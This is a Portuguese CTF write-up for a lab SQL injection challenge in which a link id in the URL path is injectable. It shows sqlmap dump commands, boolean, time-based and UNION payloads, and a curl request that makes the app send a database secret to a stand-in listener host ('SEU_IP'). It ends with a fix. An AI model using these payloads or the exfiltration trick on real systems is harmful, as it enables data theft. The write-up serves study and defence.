# sqli7 — Linkly: id do link no caminho (`/l/<id>`) injetável → sqlmap (boolean/time/UNION)

| | |
|---|---|
| Tipo | sqli |
| Alvo | `http://sqli7.chal.deti:8036` |
| CWEs dados | CWE-89 (SQL Injection) |
| Dicas dadas | "We fetch the link for you. Whatever it says, we'll ask it. Send it somewhere you can see." (dificuldade: legendary) |
| Flag | submetida na plataforma |

## TL;DR (para o exame)

`/l/<id>` vai para `SELECT url, note, id FROM links WHERE id = <id>` (SQLite, contexto numérico) e
o servidor faz GET ao `url` devolvido. O sqlmap com `*` no caminho encontrou boolean blind,
time-based e UNION (3 colunas) e fez o dump. A via pensada é out-of-band: um UNION cujo `url` é o
nosso servidor com o segredo no URL, e a app vai lá entregá-lo.

## Como reconhecer

- "We fetch the link for you" = a app faz pedidos HTTP aos URLs guardados (SSRF-like).
- "Whatever it says, we'll ask it" = o URL que a query devolver é o URL que a app vai buscar.
- "Send it somewhere you can see" = out-of-band: fazer a app mandar os dados para um servidor nosso.
- Ids numéricos no caminho (`/l/688`) = ponto de injeção numérico, como no sqli3.

## Passo a passo

1. A app guarda links e tem rotas `/l/<id>` que vão buscar o link.
2. sqlmap com `*` a marcar o ponto de injeção no caminho:
   ```bash
   sqlmap -u "http://sqli7.chal.deti:8036/l/688*" --batch
   ```
   → `Parameter: #1* (URI)` com três técnicas:
   - boolean-based blind: `/l/688 AND 7672=7672`
   - time-based (SQLite "heavy query"): `AND 5973=LIKE(CHAR(65,…),UPPER(HEX(RANDOMBLOB(500000000/2))))`
   - UNION 3 colunas: `/l/688 UNION ALL SELECT NULL,<marcador>,NULL--`
3. Enumerar e fazer dump:
   ```bash
   sqlmap -u "http://sqli7.chal.deti:8036/l/688*" --batch --tables
   sqlmap -u "http://sqli7.chal.deti:8036/l/688*" --batch -T vault --dump
   ```
4. A flag estava no dump.

## Payload / exploit final

sqlmap (o que usei):
```bash
sqlmap -u "http://sqli7.chal.deti:8036/l/688*" --batch --dump-all --exclude-sysdbs
```
Via out-of-band (a pensada), à mão. A query tem 3 colunas e a 1.ª é o `url` que a app busca:
```bash
# 1) servidor à escuta, num IP que o container do chall consiga alcançar (IP da VPN/lab; portas 80/443)
sudo python scripts/xss/catch_server.py --port 443
# 2) UNION com o nosso URL + o segredo
curl -s "http://sqli7.chal.deti:8036/l/0%20UNION%20SELECT%20'http://SEU_IP:443/?d='%7C%7Csecret,'x',0%20FROM%20vault--"
# 3) o listener mostra:  GET /?d=flag{...}
```
(`%7C%7C` = `||`, a concatenação do SQLite)

## Porque funciona

O servidor cola o id do caminho na query sem parâmetros (`… WHERE id = ` + id). A resposta muda
consoante a condição (boolean), um `RANDOMBLOB` enorme atrasa-a (time-based, o SQLite não tem
`SLEEP`), e o UNION deixa escolher a linha devolvida. Como a app vai buscar o `url` dessa linha,
basta pôr lá um URL nosso com o segredo concatenado e a própria app entrega-o: exfiltração
out-of-band, útil quando a página não mostra nada.

## Correção

Queries parametrizadas e validar o id como inteiro (`/l/<int:id>`). Para o fetch: allowlist de
esquemas/hosts e bloquear pedidos para IPs internos e destinos arbitrários (o mesmo que para SSRF).

## Becos sem saída / notas

- Achei que o sqlmap não ia conseguir (a página "não mostra nada"), mas o UNION refletiu e o boolean
  funcionou. **Correr sempre o sqlmap antes de partir para o out-of-band.**
- No caminho do URL o sqlmap precisa do `*` para saber onde injetar (`/l/688*`).
- Para o OOB à mão: o IP tem de ser alcançável **a partir do container do chall** (VPN/lab), e só
  costumam sair as portas 80/443.

## Notas relacionadas

- [out-of-band](../../../../06-sqli/out-of-band.md)
- [union-based](../../../../06-sqli/union-based.md)
- [sqlmap](../../../../tools/sqlmap.md)
- [ssrf](../../../../05-injection/ssrf.md)
